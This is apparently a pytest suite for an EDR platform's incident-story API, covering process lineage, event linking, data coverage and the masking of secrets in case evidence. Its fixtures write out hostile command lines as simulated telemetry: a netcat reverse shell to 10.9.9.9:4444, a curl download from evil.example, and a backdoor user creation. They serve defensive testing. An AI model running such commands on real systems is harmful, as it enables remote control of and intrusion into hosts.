"""História do incidente (openedr.incident_story, GET /api/alerts/{id}/incident-story and
GET /api/devices/{id}/incident-story): ancestors and descendants several levels deep by process guid, files, connections
and DNS tied by pid + the process's life (weak) and detections/observations by guid (strong), prevalence of the hash,
image and command line in the organisation, the confidence apart from the severity, the bounds and what they cut."""

import json
import time

import pytest

from openedr import incident_story
from openedr.db import session_scope
from openedr.http import ApiError
from openedr.models import AuditEvent
from tests import agent_rows as ar
from tests.conftest import auth, enroll, feed_request, login, make_enrollment_token, make_tenant, make_user
from tests.test_behavior import CONTRACT_CHAIN, observation

BOOT = "5e6f7a8b"
G_SSHD, G_BASH, G_NC, G_SH, G_CURL, G_CRON = (
    f"{BOOT}:{p}:{t}" for p, t in ((100, 50), (200, 900), (300, 950), (400, 990), (500, 995), (300, 5000))
)
SHA = "ef" * 32
LINEAGE = [
    {"guid": G_NC, "pid": 300, "ppid": 200, "exe": "/usr/bin/nc", "cmdline": "nc -e /bin/sh 10.9.9.9 4444",
     "uid": 1000, "user": "ana"},
    {"guid": G_BASH, "pid": 200, "ppid": 100, "exe": "/usr/bin/bash", "cmdline": "bash -i", "uid": 1000,
     "user": "ana"},
    {"guid": G_SSHD, "pid": 100, "ppid": 1, "exe": "/usr/sbin/sshd", "cmdline": "sshd: ana [priv]", "uid": 0,
     "user": "root"},
]  # fmt: skip


@pytest.fixture
def org(api, gw):
    tenant = make_tenant()
    _, analyst = make_user(tenant, "analyst")
    _, viewer = make_user(tenant, "viewer")
    device = enroll(gw, make_enrollment_token(tenant))
    other_host = enroll(gw, make_enrollment_token(tenant), hostname="host-2")
    return {
        "tenant": tenant,
        "device": device,
        "other_host": other_host,
        "analyst": login(api, analyst),
        "viewer": login(api, viewer),
    }


def _post(gw, device, items, batch_id=1):
    body, headers = feed_request(device, items, batch_id=batch_id)
    r = gw.post(f"/devices/{device['device_id']}/feeds/x", content=body, headers=headers)
    assert r.status_code == 202, r.text


def _nc_detection(alert_id, ts):
    row = ar.detection(alert_id, 300, exe="/usr/bin/nc", sha256=SHA, ts=ts)
    row["columns"].update(
        ppid="200",
        parent_exe="/usr/bin/bash",
        process_guid=G_NC,
        parent_guid=G_BASH,
        lineage=json.dumps(LINEAGE),
        context_source="engine",
    )
    return row


def _l2_detection(alert_id, ts):
    """An L2 alert (behavioral rule promoted to alert) on curl: the rule's confidence comes with it."""
    row = ar.detection(alert_id, 500, name="Arquivo baixado e executado", exe="/usr/bin/curl", ts=ts)
    row["columns"].update(
        process_guid=G_CURL,
        parent_guid=G_SH,
        context_source="engine",
        policy_id="OEDR-BHV-0002",
        threat_source="behavioral",
        rule_id="OEDR-BHV-0002",
        rule_version="2",
        rule_title="Arquivo baixado e executado",
        confidence="medium",
        detection_id="bhv-0011223344556677",
        mode="alert",
        behavior_scope="host",
        behavior_chain=json.dumps(CONTRACT_CHAIN, separators=(",", ":")),
    )
    return row


def _scene(gw, org):
    now = int(time.time())
    obs = observation("st-obs-1", "bhv-aabbccddeeff0011", ts=now - 38)
    obs["columns"]["process_guid"] = G_SH
    _post(
        gw,
        org["device"],
        [
            # sshd started before the telemetry: only the alert's lineage knows it
            ar.process(200, 100, "/usr/bin/bash", "bash -i", now - 60, guid=G_BASH, parent_guid=G_SSHD),
            ar.process(300, 200, "/usr/bin/nc", "nc -e /bin/sh 10.9.9.9 4444", now - 50, guid=G_NC, parent_guid=G_BASH),
            ar.process(400, 300, "/bin/sh", "sh", now - 40, guid=G_SH, parent_guid=G_NC),
            ar.process(500, 400, "/usr/bin/curl", "curl -o /tmp/x http://evil.example", now - 39, guid=G_CURL,
                       parent_guid=G_SH),
            # pid 300 reused by an unrelated process: nc's life (and its pid + window ties) ends here
            ar.process(300, 1, "/usr/sbin/cron", "cron", now - 30, guid=G_CRON, parent_guid=f"{BOOT}:1:1"),
            ar.file(300, "/usr/bin/nc", "write", "/tmp/payload", now - 45),
            ar.file(300, "/usr/bin/nc", "write", "/tmp/second", now - 44),
            ar.file(300, "/usr/sbin/cron", "write", "/var/spool/cron/x", now - 20),  # cron's, never nc's
            ar.network(400, "/bin/sh", "10.9.9.9", 4444, ts=now - 39),
            ar.dns(500, "/usr/bin/curl", "evil.example", now - 39),
            _nc_detection("st-nc", now - 45),
            _l2_detection("st-l2", now - 38),
            obs,
        ],
    )  # fmt: skip
    # the same command line and image on another host of the organisation: prevalence 2 hosts
    _post(
        gw,
        org["other_host"],
        [
            ar.process(
                301, 1, "/usr/bin/nc", "nc -e /bin/sh 10.9.9.9 4444", now - 100, guid="9:301:1", parent_guid="9:1:1"
            )
        ],
    )
    return now


def _alert_id(api, token, external_id):
    r = api.get("/api/alerts", params={"status": ""}, headers=auth(token))
    assert r.status_code == 200, r.text
    return {a["external_id"]: a for a in r.json()["items"]}[external_id]["id"]


def _by_guid(story):
    return {n["guid"]: n for n in story["nodes"]}


def test_the_story_of_a_detection_walks_up_and_down_and_ties_what_each_process_did(api, gw, org):
    _scene(gw, org)
    t = org["analyst"]
    alert_id = _alert_id(api, t, "st-nc")
    r = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t))
    assert r.status_code == 200, r.text
    s = r.json()
    assert s["found"] and s["root"] == G_NC and s["device_id"] == org["device"]["device_id"]
    assert s["alert"]["id"] == alert_id and s["alert"]["confidence"] == "" and s["alert"]["severity"] == "high"
    assert s["limits"] == {
        "ancestors": 32,
        "depth": 4,
        "nodes": 150,
        "window_hours": 6,
        "items": 20,
        "prevalence_days": 30,
    }
    assert s["truncated"] == {"ancestors": False, "nodes": False, "depth": False, "items": False, "siblings": False}
    # root first after its ancestors (root of the tree first), then the levels below; sshd's parent pid is 1: init
    assert [n["guid"] for n in s["nodes"]] == ["inferred:1", G_SSHD, G_BASH, G_NC, G_SH, G_CURL]
    nodes = _by_guid(s)
    init = nodes["inferred:1"]
    assert (init["relation"], init["level"], init["source"], init["pid"]) == ("ancestor", -3, "inferred", 1)
    assert s["ancestry"] == {
        "complete": True,
        "stop": "root",
        "missing_pid": None,
        "links": {"guid": 2, "inferred": 1},
    }
    assert nodes[G_SSHD]["link_to_parent"] == "inferred" and init["link_to_parent"] is None
    assert [(nodes[g]["relation"], nodes[g]["level"]) for g in (G_SSHD, G_BASH, G_NC, G_SH, G_CURL)] == [
        ("ancestor", -2),
        ("ancestor", -1),
        ("root", 0),
        ("descendant", 1),
        ("descendant", 2),
    ]
    assert nodes[G_SSHD]["source"] == "lineage" and nodes[G_SSHD]["path"] == "/usr/sbin/sshd"
    assert nodes[G_BASH]["source"] == "telemetry" and nodes[G_CURL]["parent_guid"] == G_SH
    assert all(n["link_to_parent"] == "guid" for n in s["nodes"] if n["parent_guid"])
    # what each process started, as far as the story knows; sh and curl are off the chain to the detection
    assert {g: nodes[g]["children_total"] for g in nodes} == {
        "inferred:1": None,
        G_SSHD: 1,
        G_BASH: 1,
        G_NC: 1,
        G_SH: 1,
        G_CURL: 0,
    }
    assert s["tree"] == {"has_more_than_path": True, "off_path": 2, "reason": None}
    assert s["siblings"] == {"shown": 0, "omitted": 0, "per_parent": 25, "max": 150}

    nc = nodes[G_NC]
    # nc's life ends where cron reused its pid: cron's file write is not nc's
    assert nc["end_reason"] == "pid_reused"
    assert [f["target_path"] for f in nc["files"]["items"]] == ["/tmp/payload", "/tmp/second"]
    assert all(f["link"] == "pid_window" and f["exe_match"] for f in nc["files"]["items"])
    assert nc["files"]["total"] == 2 and not nc["files"]["truncated"]
    [conn] = nodes[G_SH]["network"]["items"]
    assert (conn["remote_address"], conn["remote_port"], conn["link"]) == ("10.9.9.9", 4444, "pid_window")
    [query] = nodes[G_CURL]["dns"]["items"]
    assert (query["query"], query["link"]) == ("evil.example", "pid_window")

    # detections by guid (strong), with the console alert; confidence only where the rule gives one
    [det] = nc["detections"]["items"]
    assert (det["link"], det["alert_id"], det["severity"], det["confidence"]) == ("guid", alert_id, "high", "")
    [l2] = nodes[G_CURL]["detections"]["items"]
    assert l2["link"] == "guid" and l2["confidence"] == "medium" and l2["alert_id"] == _alert_id(api, t, "st-l2")
    [o] = nodes[G_SH]["observations"]["items"]
    assert (o["link"], o["confidence"], o["severity"], o["rule_id"]) == ("guid", "medium", "high", "OEDR-BHV-0002")
    assert [step["kind"] for step in o["chain"]["steps"]] == ["file_write", "file_chmod", "process_start"]

    # prevalence in the organisation: the command line and the image on 2 hosts, the hash on 1
    assert nc["prevalence"]["cmdline"] == {"value": "nc -e /bin/sh 10.9.9.9 4444", "hosts": 2, "occurrences": 2}
    assert nc["prevalence"]["path"]["hosts"] == 2
    assert nc["prevalence"]["sha256"] == {"value": SHA, "hosts": 1, "occurrences": 1}
    assert nodes[G_BASH]["prevalence"]["sha256"] is None

    with session_scope() as db:
        actions = {a for (a,) in db.query(AuditEvent.action).filter(AuditEvent.tenant_id == org["tenant"])}
    assert "search.incident_story" in actions


def test_the_bounds_cut_and_say_so(api, gw, org):
    _scene(gw, org)
    t, dev = org["analyst"], org["device"]["device_id"]
    alert_id = _alert_id(api, t, "st-nc")
    shallow = api.get(f"/api/alerts/{alert_id}/incident-story", params={"depth": 1}, headers=auth(t)).json()
    assert G_CURL not in _by_guid(shallow) and G_SH in _by_guid(shallow)
    assert shallow["truncated"]["depth"] and not shallow["truncated"]["nodes"]

    few = api.get(f"/api/alerts/{alert_id}/incident-story", params={"nodes": 3, "items": 1}, headers=auth(t)).json()
    assert [n["guid"] for n in few["nodes"]] == [G_SSHD, G_BASH, G_NC]
    assert few["truncated"]["nodes"] and few["truncated"]["items"]
    files = _by_guid(few)[G_NC]["files"]
    assert len(files["items"]) == 1 and files["total"] == 2 and files["truncated"]

    up = api.get(f"/api/alerts/{alert_id}/incident-story", params={"ancestors": 1}, headers=auth(t)).json()
    assert [n["guid"] for n in up["nodes"]][:2] == [G_BASH, G_NC] and up["truncated"]["ancestors"]

    # from a process of the device (no alert): sshd is not in the telemetry, but another detection's lineage knows it
    r = api.get(f"/api/devices/{dev}/incident-story", params={"guid": G_SH}, headers=auth(t))
    assert r.status_code == 200, r.text
    by_process = r.json()
    assert by_process["alert"] is None and by_process["root"] == G_SH
    assert [n["guid"] for n in by_process["nodes"]] == ["inferred:1", G_SSHD, G_BASH, G_NC, G_SH, G_CURL]
    sshd = _by_guid(by_process)[G_SSHD]
    assert (sshd["source"], sshd["path"], sshd["ppid"]) == ("lineage", "/usr/sbin/sshd", 1)
    assert by_process["ancestry"]["complete"] is True

    for bad in ({"depth": 9}, {"nodes": 0}, {"nodes": 501}, {"window_h": 73}, {"items": 101}, {"ancestors": 33}):
        assert api.get(f"/api/alerts/{alert_id}/incident-story", params=bad, headers=auth(t)).status_code in (400, 422)


def test_the_story_is_for_analysts_of_the_tenant_and_needs_a_guid(api, gw, org):
    now = _scene(gw, org)
    t, dev = org["analyst"], org["device"]["device_id"]
    alert_id = _alert_id(api, t, "st-nc")
    assert api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(org["viewer"])).status_code == 403
    other = login(api, make_user(make_tenant(), "analyst")[1])
    assert api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(other)).status_code == 404
    assert api.get(f"/api/devices/{dev}/incident-story", params={"guid": G_NC}, headers=auth(other)).status_code == 404
    for guid in ("1:x", f"{G_NC}\n"):
        r = api.get(f"/api/devices/{dev}/incident-story", params={"guid": guid}, headers=auth(t))
        assert r.status_code == 400
    # an older agent's detection names no guid: the story points to the process tree by pid
    _post(gw, org["device"], [ar.detection("st-legacy", 42, ts=now - 5)], batch_id=2)
    legacy = api.get(f"/api/alerts/{_alert_id(api, t, 'st-legacy')}/incident-story", headers=auth(t))
    assert legacy.status_code == 409 and legacy.json()["error"]["code"] == "no_process_guid"
    # an unknown process: an empty story, never an error
    empty = api.get(f"/api/devices/{dev}/incident-story", params={"guid": f"{BOOT}:9:9"}, headers=auth(t)).json()
    assert empty["found"] is False and empty["nodes"] == []


def test_the_limits_are_checked_in_the_module_too():
    assert incident_story.Limits().window_hours == 6
    for bad in ({"depth": 9}, {"nodes": 0}, {"items": True}, {"prevalence_days": 91}):
        with pytest.raises(ApiError):
            incident_story.Limits(**bad)
    with pytest.raises(ApiError):
        incident_story.build("t", "d", "not-a-guid", incident_story.utc_now())


# ----------------------------------------------------------------------------- the detection that opened the story

G_LONG, G_OLDP, G_REUSE = f"{BOOT}:700:10", f"{BOOT}:650:5", f"{BOOT}:650:9000"
HOUR = 3600


def _long_detection(alert_id, ts, guid=G_LONG, pid=700):
    # one rule per detection: the same rule from the same parent within 10 min would be one grouped alert
    row = ar.detection(alert_id, pid, name=f"Shell {alert_id}", exe="/usr/bin/bash", sha256=SHA, ts=ts)
    row["columns"].update(process_guid=guid, parent_guid=G_OLDP, context_source="engine")
    return row


def _old_shell(gw, org):
    """A shell open since the morning (7 h ago) that only now does something detected; its parent exited long ago and
    its pid (650) was reused by an unrelated process 6.5 h before the detection, i.e. before the default window."""
    now = int(time.time())
    _post(
        gw,
        org["device"],
        [
            ar.process(650, 1, "/usr/sbin/sshd", "sshd: ana", now - 8 * HOUR, guid=G_OLDP, parent_guid=f"{BOOT}:1:1"),
            ar.process(700, 650, "/usr/bin/bash", "bash -i", now - 7 * HOUR, guid=G_LONG, parent_guid=G_OLDP),
            ar.file(700, "/usr/bin/bash", "write", "/tmp/morning", now - 7 * HOUR + 60),
            ar.process(650, 1, "/usr/bin/backup", "backup --all", now - 6 * HOUR - 1800, guid=G_REUSE,
                       parent_guid=f"{BOOT}:1:1"),
            ar.file(650, "/usr/bin/backup", "write", "/var/backup/x.tar", now - 600),
            ar.file(700, "/usr/bin/bash", "write", "/tmp/dropper.sh", now - 90),
            _long_detection("st-old-1", now - 80),
            _long_detection("st-old-2", now - 70),
            _long_detection("st-long", now - 60),
        ],
    )  # fmt: skip
    return now


def test_a_detection_of_a_process_started_hours_before_is_always_in_its_story(api, gw, org):
    """The reproduced gap: the window was centred on the process's start, so a recent detection of a process started
    7 h earlier (and what the process did around it) fell outside the default 6 h and the story opened without the
    very detection that led to it."""
    _old_shell(gw, org)
    t = org["analyst"]
    alert_id = _alert_id(api, t, "st-long")
    s = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    assert s["found"] and s["root"] == G_LONG
    assert s["window"]["anchor"] == "alert" and s["window"]["anchor_at"] == s["alert"]["observed_at"]
    assert s["before_window"] is True  # the shell started before the window: said, not hidden
    root = _by_guid(s)[G_LONG]
    assert [d["external_id"] for d in root["detections"]["items"]] == ["st-old-1", "st-old-2", "st-long"]
    assert [d["trigger"] for d in root["detections"]["items"]] == [False, False, True]
    assert [f["target_path"] for f in root["files"]["items"]] == ["/tmp/dropper.sh"]  # the morning's is before it
    assert s["trigger"] == {
        "event_id": s["alert"]["event_id"],
        "observed_at": root["detections"]["items"][2]["observed_at"],
        "node": G_LONG,
        "source": "telemetry",
        "in_window": True,
        "reason": None,
    }
    # the ancestry never depended on the window: the parent, 8 h old, is there
    parent = _by_guid(s)[G_OLDP]
    assert parent["relation"] == "ancestor" and parent["path"] == "/usr/sbin/sshd"
    # ... and its pid, reused before the window, ties nothing in the window to it (backup's file is not sshd's)
    assert parent["end_reason"] == "pid_reused" and parent["files"]["items"] == []
    assert parent["end"] < s["window"]["from"]

    # the item limit cuts the oldest-first list before the trigger: a place is kept for it
    one = api.get(f"/api/alerts/{alert_id}/incident-story", params={"items": 1}, headers=auth(t)).json()
    [only] = _by_guid(one)[G_LONG]["detections"]["items"]
    assert (only["external_id"], only["trigger"], only["alert_id"]) == ("st-long", True, alert_id)
    assert _by_guid(one)[G_LONG]["detections"]["total"] == 3 and one["trigger"]["node"] == G_LONG
    two = api.get(f"/api/alerts/{alert_id}/incident-story", params={"items": 2}, headers=auth(t)).json()
    assert [d["external_id"] for d in _by_guid(two)[G_LONG]["detections"]["items"]] == ["st-old-1", "st-long"]

    # without a detection the story of the same process is centred on its start, as before
    dev = org["device"]["device_id"]
    by_process = api.get(f"/api/devices/{dev}/incident-story", params={"guid": G_LONG}, headers=auth(t)).json()
    assert by_process["window"]["anchor"] == "process" and by_process["trigger"] is None
    assert by_process["before_window"] is False
    assert [f["target_path"] for f in _by_guid(by_process)[G_LONG]["files"]["items"]] == ["/tmp/morning"]


def test_a_trigger_the_telemetry_no_longer_has_is_rebuilt_from_the_alert_and_says_so(api, gw, org):
    from sqlalchemy import update

    from openedr.models import Alert

    _old_shell(gw, org)
    t = org["analyst"]
    alert_id = _alert_id(api, t, "st-long")
    with session_scope() as db:  # as after the telemetry's retention: the alert outlives its ev_detection row
        db.execute(
            update(Alert)
            .where(Alert.id == alert_id)
            .values(event_id="00000000-0000-4000-8000-000000000000", external_id="st-expired")
        )
    s = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    assert s["trigger"]["source"] == "alert" and s["trigger"]["reason"] == "not_in_telemetry"
    assert s["trigger"]["node"] == G_LONG
    mine = [d for d in _by_guid(s)[G_LONG]["detections"]["items"] if d["trigger"]]
    assert len(mine) == 1 and mine[0]["link"] == "alert" and mine[0]["alert_id"] == alert_id
    assert mine[0]["name"] == s["alert"]["title"] and mine[0]["severity"] == "high"


# ----------------------------------------------------------------------------- what the window could see


def test_the_story_says_what_its_window_could_see(api, gw, org):
    """ "No connection listed" must never read as "no connection made": per source the rows the data lake holds in the
    window, whether the window is older than the retention, and what the agent says about its own delivery."""
    from datetime import UTC, datetime, timedelta

    from tests.test_gateway_status import agent_status_xml

    now = _scene(gw, org)
    t, dev = org["analyst"], org["device"]
    alert_id = _alert_id(api, t, "st-nc")
    s = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    by_source = {c["source"]: c for c in s["coverage"]["sources"]}
    assert [c["source"] for c in s["coverage"]["sources"]] == ["process", "files", "network", "dns", "detections"]
    assert {k: v["rows"] for k, v in by_source.items()} == {
        "process": 5,
        "files": 3,
        "network": 1,
        "dns": 1,
        "detections": 2,
    }
    assert by_source["files"]["first"] is not None and by_source["files"]["retention_days"] == 90
    assert by_source["detections"]["retention_days"] == 365
    assert all(c["expired"] is None for c in s["coverage"]["sources"])
    assert s["coverage"]["agent"] is None  # the agent has not sent a status yet: nothing is claimed about it

    # the agent reports its own losses and backlog: shown as its CURRENT counters, never as the window's
    xml = agent_status_xml(dev["device_id"], dev["tenant_id"]).replace(
        'droppedRows="0"/>',
        'droppedRows="7" queueLostBatches="3" queueLostItems="120" queueDropsTtl="1" queueDropsQuota="2" '
        'queueDropsCorrupt="0" oldestPendingAgeSecs="1500"/>',
    )
    r = gw.post(
        f"/devices/{dev['device_id']}/status",
        content=xml,
        headers={"Authorization": f"Bearer {dev['session_bearer']}", "Content-Type": "application/xml"},
    )
    assert r.status_code == 200, r.text
    agent = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()["coverage"]["agent"]
    assert agent["as_of"] is not None and agent["reported_after_window"] is False  # the window still runs 6 h ahead
    assert (agent["backlog_seconds"], agent["dropped_rows"], agent["sensor_degraded"]) == (1500, 7, False)
    assert agent["queue_losses"]["queueLostBatches"] == 3 and agent["queue_losses"]["queueLostItems"] == 120
    assert agent["datafeed_enabled"] is True

    # a window that reaches back past a source's retention has lost rows for good, and says which
    start = datetime.fromtimestamp(now, UTC)
    late = start + timedelta(days=100)
    old = incident_story.coverage(org["tenant"], dev["device_id"], start, start + timedelta(hours=12), now=late)
    assert {c["source"]: c["expired"] for c in old["sources"]} == {
        "process": "all",
        "files": "all",
        "network": "all",
        "dns": "all",
        "detections": None,
    }
    edge = incident_story.coverage(
        org["tenant"], dev["device_id"], start, start + timedelta(hours=12), now=start + timedelta(days=90, hours=6)
    )
    assert {c["source"]: c["expired"] for c in edge["sources"]}["files"] == "part"


def test_a_row_that_names_its_process_is_tied_by_the_guid_and_never_by_the_pid(api, gw, org):
    """An agent that sends ``process_guid`` on the file, network and DNS feeds: the row is observed, not inferred.
    The rows without it (every agent released so far) stay tied by pid + life, and the answer says which is which."""
    now = _scene(gw, org)
    t = org["analyst"]

    def named(row, guid, eid):
        row["columns"].update(process_guid=guid, eid=eid)
        return row

    _post(
        gw,
        org["device"],
        [
            named(ar.file(300, "/usr/bin/nc", "write", "/tmp/named", now - 43), G_NC, "18df7e55:n1:0"),
            # nc's pid, inside nc's life, but it names another process (one the story does not show): nobody's here
            named(ar.file(300, "/usr/bin/nc", "write", "/tmp/foreign", now - 42), f"{BOOT}:300:777", "18df7e55:n2:0"),
            # the pid of sh, the guid of curl: it is curl's
            named(ar.network(400, "/usr/bin/curl", "203.0.113.7", 443, ts=now - 38), G_CURL, "18df7e55:n3:0"),
            named(ar.dns(500, "/usr/bin/curl", "named.example", now - 38), G_CURL, "18df7e55:n4:0"),
        ],
        batch_id=7,
    )
    alert_id = _alert_id(api, t, "st-nc")
    s = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    nodes = _by_guid(s)
    nc_files = {f["target_path"]: f["link"] for f in nodes[G_NC]["files"]["items"]}
    assert nc_files == {"/tmp/payload": "pid_window", "/tmp/second": "pid_window", "/tmp/named": "guid"}
    assert nodes[G_NC]["files"]["total"] == 3
    assert [(c["remote_address"], c["link"]) for c in nodes[G_SH]["network"]["items"]] == [("10.9.9.9", "pid_window")]
    assert [(c["remote_address"], c["link"]) for c in nodes[G_CURL]["network"]["items"]] == [("203.0.113.7", "guid")]
    assert {(q["query"], q["link"]) for q in nodes[G_CURL]["dns"]["items"]} == {
        ("evil.example", "pid_window"),
        ("named.example", "guid"),
    }
    by_source = {c["source"]: c for c in s["coverage"]["sources"]}
    assert {k: (v["rows"], v["identified"]) for k, v in by_source.items()} == {
        "process": (5, 5),
        "files": (5, 2),
        "network": (2, 1),
        "dns": (2, 1),
        "detections": (2, 2),
    }
    # The related events of the detection follow the same rule: by guid where the row names it, by pid otherwise.
    from tests.test_search import _search

    event = next(e for e in _search(api, t, feed="detections")["items"] if e["columns"].get("alert_id") == "st-nc")
    related = api.get(f"/api/events/{event['event_id']}/related", headers=auth(t)).json()
    files = {e["columns"]["target_path"]: e["related_by"] for e in related["related"] if e["feed"] == "file_events"}
    assert files["/tmp/named"] == "guid" and files["/tmp/payload"] == "pid" and "/tmp/foreign" not in files


def test_the_story_says_what_the_agent_lost_in_its_window(api, gw, org):
    """The agent's totals say the device has gaps; the history of what each status added says whether THIS window
    has them (openedr.loss_history)."""
    from tests.test_gateway_status import agent_status_xml

    _scene(gw, org)
    t, dev = org["analyst"], org["device"]
    alert_id = _alert_id(api, t, "st-nc")

    def status(lost, batches):
        xml = (
            agent_status_xml(dev["device_id"], dev["tenant_id"])
            .replace('lostSamples="0" ', f'lostSamples="{lost}" ')
            .replace(
                'droppedRows="0"/>', f'droppedRows="0" queueLostBatches="{batches}" queueLostItems="{batches * 10}"/>'
            )
        )
        r = gw.post(
            f"/devices/{dev['device_id']}/status",
            content=xml,
            headers={"Authorization": f"Bearer {dev['session_bearer']}", "Content-Type": "application/xml"},
        )
        assert r.status_code == 200, r.text

    def losses():
        return api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()["coverage"]["losses"]

    before = losses()
    assert before["tracked_since"] is None and before["covers_window"] is False  # no status yet: nothing is claimed
    status(4, 2)  # the totals the agent already had: a base, not a loss of this window
    base = losses()
    assert base["tracked_since"] is not None and base["covers_window"] is False  # the window starts 6 h before it
    assert base["collection"]["sensor_samples"] == 0 and base["queue"]["queue_batches"] == 0
    status(30, 3)
    after = losses()
    assert after["collection"]["sensor_samples"] == 26 and after["collection"]["from"] <= after["collection"]["to"]
    assert (after["queue"]["queue_batches"], after["queue"]["queue_items"]) == (1, 10)


# ----------------------------------------------------------------------------- the story as case evidence


def test_command_line_secrets_are_masked_and_the_rest_stays_readable():
    from openedr.redaction import MASK, redact_command_line, redact_document

    # Built from parts, so the source never holds a literal curl credential (gitleaks rule curl-auth-user).
    curl_user = "curl -u " + "admin:" + "hunter2 https://x"
    cases = {
        curl_user: "curl -u admin:*** https://x",
        "mysql --password=S3cret -h db": "mysql --password=*** -h db",
        "psql postgres://app:pw123@db:5432/x": "psql postgres://app:***@db:5432/x",
        'curl -H "Authorization: Bearer abc.def" https://api': 'curl -H "Authorization: Bearer ***" https://api',
        "AWS_SECRET_ACCESS_KEY=abcd aws s3 ls": "AWS_SECRET_ACCESS_KEY=*** aws s3 ls",
        "x.exe --token abcdef /password:Zed": "x.exe --token *** /password:***",
        "wget https://s/x?sig=AAA&token=BBB&a=1": "wget https://s/x?sig=***&token=***&a=1",
        "bash -i": "bash -i",
        "git clone https://github.com/org/repo.git": "git clone https://github.com/org/repo.git",
        "tool --pass-through 3 --path /tmp": "tool --pass-through 3 --path /tmp",
        # tools that take the secret as a bare argument: the flag does not say "password", the tool does
        "mysql -u root -pS3cret -h db shop": "mysql -u root -p*** -h db shop",
        "/usr/bin/mysqldump -uapp -pS3cret shop": "/usr/bin/mysqldump -uapp -p*** shop",
        "mysql -u root -p shop -P 3306": "mysql -u root -p shop -P 3306",  # "-p " asks at the prompt; -P is the port
        "sshpass -p hunter2 ssh ana@host": "sshpass -p *** ssh ana@host",
        "sshpass -phunter2 ssh ana@host": "sshpass -p*** ssh ana@host",
        r"C:\Tools\PsExec64.exe \\srv -u adm -p Zed123 cmd": r"C:\Tools\PsExec64.exe \\srv -u adm -p *** cmd",
        "plink.exe -ssh root@h -pw Zed123 id": "plink.exe -ssh root@h -pw *** id",
        "7z a -pS3cret out.7z docs": "7z a -p*** out.7z docs",
        "unzip -P S3cret a.zip": "unzip -P *** a.zip",
        "openssl enc -aes-256-cbc -pass pass:S3cret -in a": "openssl enc -aes-256-cbc -pass pass:*** -in a",
        "net user backdoor P@ssw0rd /add": "net user backdoor *** /add",
        "net user ana /domain": "net user ana /domain",
        "net user ana * /add": "net user ana * /add",
        'powershell ConvertTo-SecureString "P@ss" -AsPlainText -Force': (
            "powershell ConvertTo-SecureString *** -AsPlainText -Force"
        ),
        "powershell ConvertTo-SecureString $pw -AsPlainText": "powershell ConvertTo-SecureString $pw -AsPlainText",
        'curl -H "X-Api-Key: abc123" https://api': 'curl -H "X-Api-Key: ***" https://api',
        "ssh -p 2222 ana@host": "ssh -p 2222 ana@host",  # a port, and ssh is not one of those tools
        "cp -p a b; ps -p 1": "cp -p a b; ps -p 1",
        "echo done | mysql -u root shop": "echo done | mysql -u root shop",
    }
    for raw, want in cases.items():
        assert redact_command_line(raw)[0] == want, raw
    assert redact_command_line("x --token=a --password b")[1] == 2
    once, n = redact_command_line(curl_user)
    assert redact_command_line(once) == (once, 0) and n == 1 and MASK in once  # idempotent
    doc = {
        "nodes": [
            {
                "cmdline": "a --token=x",
                "path": "/opt/--token=keep",
                "prevalence": {"cmdline": {"value": "a --token=x", "hosts": 1}},
                "detections": {"items": [{"cmdline": "b --secret=y"}]},
            }
        ]
    }
    masked, total = redact_document(doc)
    node = masked["nodes"][0]
    assert total == 3 and node["cmdline"] == "a --token=***" and node["path"] == "/opt/--token=keep"
    assert node["prevalence"]["cmdline"] == {"value": "a --token=***", "hosts": 1}
    assert node["detections"]["items"][0]["cmdline"] == "b --secret=***"
    assert doc["nodes"][0]["cmdline"] == "a --token=x"  # the original is not touched


def test_the_story_is_attached_to_a_case_as_versioned_evidence_with_secrets_masked(api, gw, org):
    import hashlib

    now = _scene(gw, org)
    _post(
        gw,
        org["device"],
        [
            ar.process(
                600,
                300,
                "/usr/bin/mysql",
                "mysql --password=S3cret -h db",
                now - 48,
                guid=f"{BOOT}:600:970",
                parent_guid=G_NC,
            )
        ],
        batch_id=3,
    )
    t = org["analyst"]
    alert_id = _alert_id(api, t, "st-nc")
    created = api.post("/api/cases", headers=auth(t), json={"title": "Shell reverso em web-01", "alert_id": alert_id})
    assert created.status_code == 201, created.text
    case = created.json()["id"]
    url = f"/api/alerts/{alert_id}/incident-story/snapshot"

    r = api.post(url, headers=auth(t), json={"case_id": case})
    assert r.status_code == 201, r.text
    out = r.json()
    assert out["schema"] == "segark.incident-story/1" and out["secrets_masked"] == 2  # the node and its prevalence
    attachment = out["attachment"]
    assert attachment["media_type"] == "application/json" and attachment["filename"].startswith("historia-")
    notes = api.get(f"/api/cases/{case}/notes", headers=auth(t)).json()["items"]
    assert notes[0]["attachment"]["id"] == attachment["id"] and "anexada" in notes[0]["body"]

    blob = api.get(f"/api/cases/{case}/evidence/{attachment['id']}", headers=auth(t))
    assert blob.status_code == 200 and hashlib.sha256(blob.content).hexdigest() == attachment["sha256"]
    doc = blob.json()
    assert doc["schema"] == "segark.incident-story/1" and doc["alert"]["id"] == alert_id
    assert doc["redaction"] == {"command_line_secrets_masked": 2} and doc["captured_by"]
    story = doc["story"]
    assert story["root"] == G_NC and story["trigger"]["node"] == G_NC and story["coverage"]["sources"]
    mysql = next(n for n in story["nodes"] if n["path"] == "/usr/bin/mysql")
    assert mysql["cmdline"] == "mysql --password=*** -h db" and "S3cret" not in blob.text
    # the telemetry itself is untouched: the live story still reads what the agent sent
    live = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    assert next(n for n in live["nodes"] if n["path"] == "/usr/bin/mysql")["cmdline"] == "mysql --password=S3cret -h db"

    # the analyst's own note, the bounds as query parameters, and the case's rules
    noted = api.post(url, params={"depth": 1}, headers=auth(t), json={"case_id": case, "note": "Antes do isolamento."})
    assert noted.status_code == 201 and api.get(f"/api/cases/{case}/notes", headers=auth(t)).json()["items"][0][
        "body"
    ] == ("Antes do isolamento.")
    assert api.post(url, headers=auth(org["viewer"]), json={"case_id": case}).status_code == 403
    assert api.post(url, headers=auth(t), json={"case_id": case, "extra": 1}).status_code in (400, 422)
    other = login(api, make_user(make_tenant(), "analyst")[1])
    assert api.post(url, headers=auth(other), json={"case_id": case}).status_code == 404
